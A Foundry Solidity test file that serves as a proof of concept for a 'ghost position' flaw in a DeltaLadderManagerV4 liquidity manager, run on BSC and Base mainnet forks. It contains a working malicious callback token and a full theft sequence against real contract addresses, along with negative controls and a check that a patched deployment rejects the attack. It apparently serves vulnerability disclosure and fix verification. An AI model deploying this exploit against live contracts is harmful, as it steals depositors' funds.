// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
    function transferFrom(address,address,uint256) external returns (bool);
}
interface IWETH is IERC20 { function deposit() external payable; }
interface IPermit2 { function approve(address token, address spender, uint160 amount, uint48 expiration) external; }
struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
struct V4Rung { int24 tickLower; int24 tickUpper; uint256 liquidity; uint128 amount0Max; uint128 amount1Max; }
interface IDeltaLadderManagerV4 {
    function openV4(PoolKey calldata key, V4Rung[] calldata rungs, uint256 deadline) external payable returns (uint256[] memory tokenIds);
    function ownerOfV4(uint256 tokenId) external view returns (address);
    function closeV4Batch(uint256[] calldata tokenIds, uint128[] calldata amount0Mins, uint128[] calldata amount1Mins, bytes[] calldata feeHookData, bytes[] calldata closeHookData, uint256 deadline) external;
    function openPaused() external view returns (bool);
}
interface IPositionManager {
    function nextTokenId() external view returns (uint256);
    function ownerOf(uint256 tokenId) external view returns (address);
    function transferFrom(address from, address to, uint256 tokenId) external;
    function modifyLiquidities(bytes calldata unlockData, uint256 deadline) external payable;
}
interface IPoolManager { function initialize(PoolKey calldata key, uint160 sqrtPriceX96) external returns (int24 tick); }

contract CallbackTokenFresh {
    string public constant name = "Callback Token";
    string public constant symbol = "CB";
    uint8 public constant decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    address public manager; address public posm; address public permit2; address public other;
    PoolKey public key; address public ghostTo; uint256 public ghosts; uint256 public firstGhost;
    uint256 public ghostLiquidity = 1e12;
    constructor() {}
    function init(address manager_, PoolKey calldata k, address posm_, address permit2_) external {
        manager = manager_; key = k; posm = posm_; permit2 = permit2_;
        other = k.currency0 != address(this) ? k.currency0 : k.currency1;
        allowance[address(this)][permit2_] = type(uint256).max;
        allowance[address(this)][posm_] = type(uint256).max;
        IERC20(other).approve(permit2_, type(uint256).max);
        IPermit2(permit2_).approve(address(this), posm_, type(uint160).max, type(uint48).max);
        IPermit2(permit2_).approve(other, posm_, type(uint160).max, type(uint48).max);
    }
    function mint(address to, uint256 amount) external { totalSupply += amount; balanceOf[to] += amount; }
    function fundOther(address token, uint256 amount) external { IERC20(token).transferFrom(msg.sender, address(this), amount); }
    function arm(address to, uint256 n) external { ghostTo = to; ghosts = n; }
    function approve(address spender, uint256 value) external returns (bool) {
        allowance[msg.sender][spender] = value;
        if (msg.sender == manager && spender == permit2 && value == 0 && ghosts > 0) {
            uint256 n = ghosts; ghosts = 0;
            firstGhost = IPositionManager(posm).nextTokenId();
            bytes memory actions = new bytes(n + 1);
            bytes[] memory params = new bytes[](n + 1);
            for (uint256 i; i < n; i++) {
                actions[i] = bytes1(uint8(0x02));
                params[i] = abi.encode(key, int24(-600), int24(600), ghostLiquidity, type(uint128).max, type(uint128).max, ghostTo, bytes(""));
            }
            actions[n] = bytes1(uint8(0x0d));
            params[n] = abi.encode(key.currency0, key.currency1);
            IPositionManager(posm).modifyLiquidities(abi.encode(actions, params), block.timestamp);
        }
        return true;
    }
    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount; balanceOf[to] += amount; return true;
    }
    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        if (a != type(uint256).max) allowance[from][msg.sender] = a - amount;
        balanceOf[from] -= amount; balanceOf[to] += amount; return true;
    }
}

contract FreshDeltaBSC is Test {
    address constant MGR4 = 0xc774edbEaf3e190b8fE9B9EBC753b58408949430;
    address constant POSM = 0x7A4a5c919aE2541AeD11041A1AEeE68f1287f95b;
    address constant PM = 0x28e2Ea090877bF75740558f6BFB36A5ffeE9e9dF;
    address constant PERMIT2 = 0x000000000022D473030F116dDEE9F6B43aC78BA3;
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    uint256 constant FORK_BLOCK = 140736546;
    CallbackTokenFresh cb; PoolKey key; uint256 deadline;

    function setUp() public {
        vm.createSelectFork("https://bsc-rpc.publicnode.com", FORK_BLOCK);
        assertFalse(IDeltaLadderManagerV4(MGR4).openPaused(), "manager must be unpaused");
        deadline = block.timestamp + 1000;
        cb = new CallbackTokenFresh();
        if (address(cb) < WBNB) { key = PoolKey(address(cb), WBNB, 3000, 60, address(0)); }
        else { key = PoolKey(WBNB, address(cb), 3000, 60, address(0)); }
        IPoolManager(PM).initialize(key, uint160(1 << 96));
        cb.init(MGR4, key, POSM, PERMIT2);
        cb.mint(address(cb), 5 ether);
        address funder = address(0xF00D);
        vm.deal(funder, 10 ether);
        vm.startPrank(funder);
        IWETH(WBNB).deposit{value: 5 ether}();
        IWETH(WBNB).approve(address(cb), type(uint256).max);
        cb.fundOther(WBNB, 5 ether);
        vm.stopPrank();
    }
    function _fund(address who, uint256 cbAmt, uint256 wbnbAmt) internal {
        vm.deal(who, 10 ether);
        cb.mint(who, cbAmt);
        vm.startPrank(who);
        IWETH(WBNB).deposit{value: wbnbAmt}();
        IERC20(WBNB).approve(MGR4, type(uint256).max);
        IERC20(address(cb)).approve(MGR4, type(uint256).max);
        vm.stopPrank();
    }
    function _open(address who) internal returns (uint256[] memory ids) {
        V4Rung[] memory rungs = new V4Rung[](1);
        rungs[0] = V4Rung(int24(-600), int24(600), 1e18, 1 ether, 1 ether);
        vm.prank(who);
        ids = IDeltaLadderManagerV4(MGR4).openV4(key, rungs, deadline);
    }
    function _addLiquidity(address victim, uint256 tokenId, uint256 liq) internal {
        vm.deal(victim, 200 ether);
        cb.mint(victim, 100 ether);
        vm.startPrank(victim);
        IWETH(WBNB).deposit{value: 100 ether}();
        IERC20(WBNB).approve(PERMIT2, type(uint256).max);
        IERC20(address(cb)).approve(PERMIT2, type(uint256).max);
        IPermit2(PERMIT2).approve(WBNB, POSM, type(uint160).max, type(uint48).max);
        IPermit2(PERMIT2).approve(address(cb), POSM, type(uint160).max, type(uint48).max);
        bytes memory actions = abi.encodePacked(uint8(0x00), uint8(0x0d));
        bytes[] memory params = new bytes[](2);
        params[0] = abi.encode(tokenId, liq, type(uint128).max, type(uint128).max, bytes(""));
        params[1] = abi.encode(key.currency0, key.currency1);
        IPositionManager(POSM).modifyLiquidities(abi.encode(actions, params), deadline);
        vm.stopPrank();
    }
    function _one(uint256 x) internal pure returns (uint256[] memory a) { a = new uint256[](1); a[0] = x; }
    function _zero128() internal pure returns (uint128[] memory a) { a = new uint128[](1); a[0] = 0; }
    function _oneBytes() internal pure returns (bytes[] memory a) { a = new bytes[](1); a[0] = bytes(""); }

    function test_Positive_CurrentBlock_GhostRecordAndTheft() public {
        emit log_named_uint("BSC fork block", block.number);
        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _fund(attacker, 2 ether, 2 ether);
        cb.arm(attacker, 3);
        uint256[] memory ids = _open(attacker);
        uint256 g = cb.firstGhost();
        emit log_named_uint("ids length", ids.length);
        assertEq(ids.length, 4, "1 real id + 3 ghost ids recorded");
        for (uint256 i; i < 3; i++) {
            assertEq(IDeltaLadderManagerV4(MGR4).ownerOfV4(g + i), attacker, "ghost recorded as attacker's");
            assertEq(IPositionManager(POSM).ownerOf(g + i), attacker, "ghost still held by attacker");
        }
        vm.prank(attacker);
        IPositionManager(POSM).transferFrom(attacker, victim, g);
        _addLiquidity(victim, g, 2e21);
        vm.prank(victim);
        IPositionManager(POSM).transferFrom(victim, MGR4, g);
        assertEq(IPositionManager(POSM).ownerOf(g), MGR4, "manager holds ghost");
        assertEq(IDeltaLadderManagerV4(MGR4).ownerOfV4(g), attacker, "record still attacker");
        uint256 atkCbBefore = IERC20(address(cb)).balanceOf(attacker);
        uint256 atkEthBefore = attacker.balance;
        vm.prank(attacker);
        IDeltaLadderManagerV4(MGR4).closeV4Batch(_one(g), _zero128(), _zero128(), _oneBytes(), _oneBytes(), deadline);
        uint256 gotCb = IERC20(address(cb)).balanceOf(attacker) - atkCbBefore;
        uint256 gotEth = attacker.balance - atkEthBefore;
        emit log_named_uint("attacker cb gained", gotCb);
        emit log_named_uint("attacker ETH gained", gotEth);
        assertGt(gotCb, 0, "attacker took victim cb");
        assertGt(gotEth, 0, "attacker took victim WBNB as ETH");
    }

    function test_Negative_NoCallbackGhostsZero() public {
        address attacker = address(0xA11CE);
        _fund(attacker, 2 ether, 2 ether);
        cb.arm(attacker, 0);
        uint256[] memory ids = _open(attacker);
        emit log_named_uint("ids length no callback", ids.length);
        assertEq(ids.length, 1, "no extra ghost id without callback");
        uint256 real = ids[0];
        assertEq(IPositionManager(POSM).ownerOf(real), MGR4, "manager holds real id");
        assertEq(IDeltaLadderManagerV4(MGR4).ownerOfV4(real), attacker, "beneficiary recorded for real id");
    }

    function test_Negative_GhostWithoutVictimRevertsOnClose() public {
        address attacker = address(0xA11CE);
        _fund(attacker, 2 ether, 2 ether);
        cb.arm(attacker, 1);
        uint256[] memory ids = _open(attacker);
        uint256 g = cb.firstGhost();
        assertEq(ids.length, 2, "1 real + 1 ghost");
        assertEq(IPositionManager(POSM).ownerOf(g), attacker, "attacker holds ghost");
        vm.prank(attacker);
        vm.expectRevert();
        IDeltaLadderManagerV4(MGR4).closeV4Batch(_one(g), _zero128(), _zero128(), _oneBytes(), _oneBytes(), deadline);
        emit log_string("ghost never moved to manager: closeV4Batch reverted");
    }

    function test_Negative_NonBeneficiaryCannotCloseFundedGhost() public {
        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _fund(attacker, 2 ether, 2 ether);
        cb.arm(attacker, 1);
        uint256[] memory ids = _open(attacker);
        uint256 g = cb.firstGhost();
        vm.prank(attacker);
        IPositionManager(POSM).transferFrom(attacker, victim, g);
        _addLiquidity(victim, g, 2e21);
        vm.prank(victim);
        IPositionManager(POSM).transferFrom(victim, MGR4, g);
        vm.prank(address(0xBAD));
        vm.expectRevert();
        IDeltaLadderManagerV4(MGR4).closeV4Batch(_one(g), _zero128(), _zero128(), _oneBytes(), _oneBytes(), deadline);
        emit log_string("non-beneficiary close reverted");
    }
}

contract FreshBaseFixed is Test {
    address constant MGR_OLD = 0xc774edbEaf3e190b8fE9B9EBC753b58408949430;
    address constant MGR_NEW = 0x40415bDB5FBe2EB13b60217920cB4B173C910199;
    address constant POSM = 0x7C5f5A4bBd8fD63184577525326123B519429bDc;
    address constant PM = 0x498581fF718922c3f8e6A244956aF099B2652b2b;
    address constant PERMIT2 = 0x000000000022D473030F116dDEE9F6B43aC78BA3;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    CallbackTokenFresh cb; PoolKey key; uint256 deadline;

    function _one(uint256 x) internal pure returns (uint256[] memory a) { a = new uint256[](1); a[0] = x; }
    function _zero128() internal pure returns (uint128[] memory a) { a = new uint128[](1); a[0] = 0; }
    function _oneBytes() internal pure returns (bytes[] memory a) { a = new bytes[](1); a[0] = bytes(""); }
    function test_BaseOldPausedAndNewFixedRejectsGhost() public {
        vm.createSelectFork("https://mainnet.base.org");
        emit log_named_uint("Base fork block", block.number);
        assertTrue(IDeltaLadderManagerV4(MGR_OLD).openPaused(), "Base old V4 paused");
        assertFalse(IDeltaLadderManagerV4(MGR_NEW).openPaused(), "Base new V4 unpaused");
        deadline = block.timestamp + 1000;
        cb = new CallbackTokenFresh();
        if (address(cb) < WETH) { key = PoolKey(address(cb), WETH, 3000, 60, address(0)); }
        else { key = PoolKey(WETH, address(cb), 3000, 60, address(0)); }
        IPoolManager(PM).initialize(key, uint160(1 << 96));
        cb.init(MGR_NEW, key, POSM, PERMIT2);
        cb.mint(address(cb), 5 ether);
        address funder = address(0xF00D);
        vm.deal(funder, 10 ether);
        vm.startPrank(funder);
        IWETH(WETH).deposit{value: 5 ether}();
        IWETH(WETH).approve(address(cb), type(uint256).max);
        cb.fundOther(WETH, 5 ether);
        vm.stopPrank();
        address attacker = address(0xA11CE);
        vm.deal(attacker, 10 ether);
        cb.mint(attacker, 2 ether);
        vm.startPrank(attacker);
        IWETH(WETH).deposit{value: 2 ether}();
        IERC20(WETH).approve(MGR_NEW, type(uint256).max);
        IERC20(address(cb)).approve(MGR_NEW, type(uint256).max);
        vm.stopPrank();
        cb.arm(attacker, 3);
        V4Rung[] memory rungs = new V4Rung[](1);
        rungs[0] = V4Rung(int24(-600), int24(600), 1e18, 1 ether, 1 ether);
        vm.prank(attacker);
        (bool ok, bytes memory ret) = MGR_NEW.call(
            abi.encodeCall(IDeltaLadderManagerV4.openV4, (key, rungs, deadline))
        );
        emit log_named_string("fixed manager call ok", ok ? "true" : "false");
        assertTrue(ok, "fixed manager openV4 succeeds");
        uint256[] memory ids = abi.decode(ret, (uint256[]));
        emit log_named_uint("fixed manager returned ids length", ids.length);
        emit log_named_uint("fixed manager next token id", IPositionManager(POSM).nextTokenId());
        emit log_named_uint("callback firstGhost", cb.firstGhost());
        uint256 ghost = cb.firstGhost();
        emit log_named_address("ghost posm owner", IPositionManager(POSM).ownerOf(ghost));
        address ghostBeneficiary = IDeltaLadderManagerV4(MGR_NEW).ownerOfV4(ghost);
        emit log_named_address("ghost manager beneficiary", ghostBeneficiary);
        assertEq(ids.length, 1, "fixed manager records only own minted id");
        assertEq(IPositionManager(POSM).ownerOf(ghost), attacker, "callback still minted ghost NFT");
        assertEq(ghostBeneficiary, address(0), "fixed manager does NOT record ghost beneficiary");
        // patched control: close by attacker must revert (not beneficiary)
        vm.prank(attacker);
        vm.expectRevert();
        IDeltaLadderManagerV4(MGR_NEW).closeV4Batch(_one(ghost), _zero128(), _zero128(), _oneBytes(), _oneBytes(), deadline);
        emit log_string("fixed manager ghost not closeable by attacker");
    }
}
